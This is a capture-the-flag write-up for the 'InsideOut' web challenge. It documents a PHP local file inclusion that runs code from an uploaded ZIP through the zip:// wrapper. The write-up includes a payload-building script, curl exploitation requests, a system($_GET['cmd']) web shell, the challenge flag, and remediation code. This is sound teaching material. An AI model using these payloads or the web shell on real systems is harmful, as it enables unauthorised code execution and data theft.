
# InsideOut — Writeup

**Category:** Web  
**Difficulty:** Medium  
**Target:** https://9aae23d0-8469-insideout-37fbe.mystery-challenges.webverselabs-pro.com/  
**Flag:** `WEBVERSE{3126d59ef5253a1b7b492fb180daf314}`

## 1. Overview

InsideOut is a simulated document-vault application called Stowbox. It allows users to upload ZIP document bundles and preview or download them through a dedicated endpoint.

The vulnerability exists in the preview functionality. The application passes a user-controlled file path directly to PHP's `include()` function. Although basic path traversal and PHP file extensions are blocked, the application does not properly validate PHP stream wrappers or inspect files inside uploaded ZIP archives.

By uploading a ZIP containing a PHP file and including it through PHP's `zip://` wrapper, it is possible to execute arbitrary PHP code and read `/flag.txt`.

**Vulnerability Chain:**

1. Upload a ZIP archive containing a PHP file.
2. Bypass the filename-based upload restriction using an embedded PHP file.
3. Abuse the `zip://` stream wrapper in the download endpoint.
4. Trigger PHP code execution through `include()`.
5. Read `/flag.txt` and retrieve the flag.

## 2. Reconnaissance

The home page provides a ZIP upload form:

```html
<form method="post" action="/upload.php" enctype="multipart/form-data">
  <input type="file" name="bundle" accept=".zip" required>
  <button type="submit">Upload bundle</button>
</form>
```

Uploading a normal ZIP archive returns a stored filename:

```text
Stored as uploads/24fdfab90d93.zip
Download bundle: /download.php?file=uploads/24fdfab90d93.zip
```

The download endpoint displays the uploaded archive's contents as a preview.

This made `upload.php` and `download.php` the primary attack surfaces.

## 3. Vulnerability Analysis

### 3.1. Vulnerable download endpoint

The relevant code in `download.php`:

```php
$file = isset($_GET['file']) ? (string)$_GET['file'] : '';

if ($file === '' || strpos($file, '..') !== false) {
    exit;
}

if (strpos($file, 'uploads/') === false) {
    exit;
}

echo '<div class="pvbody">';
include($file);
echo '</div>';
```

There are several security issues:

- **Weak path validation:** `strpos($file, 'uploads/')` only checks whether the string contains `uploads/` somewhere. It does not establish that the resolved file is inside the uploads directory.
- **Insufficient traversal protection:** Blocking the substring `..` does not prevent other path-manipulation techniques.
- **Stream wrapper abuse:** PHP stream wrappers such as `zip://` are not rejected.
- **Unsafe file inclusion:** The application passes user-controlled input directly to `include()`, which can execute PHP code contained in the included file.

### 3.2. Vulnerable upload validation

The relevant upload logic:

```php
$orig = basename((string)$up['name']);

if (preg_match('/\.(php|php[0-9]|phtml|phtm|pht|phar|phps|phpt)(\.|$)/i', $orig)) {
    io_up_error('That file type is not allowed...');
}

$id = bin2hex(random_bytes(6));
$dest = __DIR__ . '/uploads/' . $id . '.zip';

move_uploaded_file($up['tmp_name'], $dest);

$za = new ZipArchive();

if ($za->open($dest) !== true) {
    // Reject invalid ZIP
}
```

The upload filter checks only the outer archive's filename. It does not inspect the names or contents of files stored inside the ZIP archive.

Therefore, a ZIP file containing a PHP script can pass the upload validation.

## 4. Exploitation

### Step 1 — Create a malicious ZIP archive

The goal is to place a PHP script inside a ZIP archive.

Create the payload using Python:

```bash
python3 - << 'PY'
import zipfile

code = "<?php echo file_get_contents('/flag.txt'); ?>"

with zipfile.ZipFile('payload.zip', 'w') as z:
    z.writestr('p.php', code)
PY
```

This creates `payload.zip` containing:

```text
p.php
```

The embedded PHP code reads `/flag.txt` when executed.

### Step 2 — Upload the ZIP archive

Set the target URL:

```bash
BASE="https://9aae23d0-8469-insideout-37fbe.mystery-challenges.webverselabs-pro.com"
```

Upload the archive while maintaining the session:

```bash
curl -s -c cookies.txt -b cookies.txt \
  -F "bundle=@payload.zip" \
  "$BASE/upload.php"
```

The application responds with a randomly generated archive name:

```text
Stored as uploads/<id>.zip
Download bundle: /download.php?file=uploads/<id>.zip
```

The generated ID consists of 12 hexadecimal characters.

### Step 3 — Abuse the PHP zip:// wrapper

The application blocks direct traversal attempts such as:

```text
/download.php?file=uploads/../flag.txt
```

However, PHP's `zip://` wrapper provides another way to reference a file inside an archive.

Use the following request:

```bash
curl -s -b cookies.txt \
  "$BASE/download.php?file=zip://uploads/<id>.zip%23p.php"
```

Here, replace `<id>` with the actual archive ID.

The `#` separator identifies the file inside the ZIP archive. It is URL-encoded as `%23` so that it is passed as part of the `file` parameter rather than being interpreted as a URL fragment.

The payload passes the application's checks:

- The input contains `uploads/`.
- The input does not contain `..`.
- PHP recognizes the `zip://` stream wrapper.
- `include()` loads and executes `p.php` from the archive.

### Step 4 — Retrieve the flag

The embedded PHP script executes:

```php
<?php echo file_get_contents('/flag.txt'); ?>
```

The response reveals the flag:

```text
WEBVERSE{3126d59ef5253a1b7b492fb180daf314}
```

### Alternative — Obtain command execution

A command-execution payload can also be placed inside the ZIP archive:

```php
<?php system($_GET['cmd'] ?? 'id'); ?>
```

After triggering inclusion, a command can be supplied through the `cmd` parameter.

The observed execution context was:

```text
uid=1123(insideout)
cwd=/var/www/html
```

Reading `/flag.txt` as this user confirms the same flag.

## 5. Root Cause

The vulnerability results from multiple security weaknesses:

1. **Local File Inclusion (LFI):** User-controlled input is passed directly to `include()`.
2. **Weak path validation:** A substring check is used instead of verifying the canonical path.
3. **Unrestricted stream wrappers:** The application accepts a `zip://` path supplied by the user.
4. **Incomplete archive validation:** The upload filter checks only the outer ZIP filename and ignores embedded executable files.

The combination allows an attacker to bypass the upload restriction and execute PHP code from inside an uploaded archive.

## 6. Remediation

### Avoid including user-controlled paths

The safest approach is to serve uploaded files as data rather than executing them.

For example:

```php
$base = realpath(__DIR__ . '/uploads');
$name = basename((string)($_GET['file'] ?? ''));

$path = realpath($base . '/' . $name);

if (
    $base === false ||
    $path === false ||
    strpos($path, $base . DIRECTORY_SEPARATOR) !== 0
) {
    http_response_code(403);
    exit;
}

header('Content-Type: application/octet-stream');
readfile($path);
```

Additional security measures:

- Never use `include()` or `require()` with user-controlled paths.
- Validate canonical paths using `realpath()`.
- Reject stream-wrapper schemes in user-supplied file paths.
- Inspect ZIP entries and reject executable content where appropriate.
- Store uploaded archives outside the web root when possible.
- Serve uploaded files with safe content types and download headers.
- Keep `allow_url_include` disabled, while remembering that this setting alone does not prevent every local stream-wrapper inclusion issue.

## 7. Key Takeaways

- Checking a filename does not validate the contents of an uploaded archive.
- Blocking `../` is not sufficient path-traversal protection.
- PHP stream wrappers can introduce unexpected file inclusion behavior.
- User-controlled paths should never be passed directly to `include()`.
- Uploaded documents should be treated strictly as data, never executable code.

## 8. Flag

```text
WEBVERSE{3126d59ef5253a1b7b492fb180daf314}
```
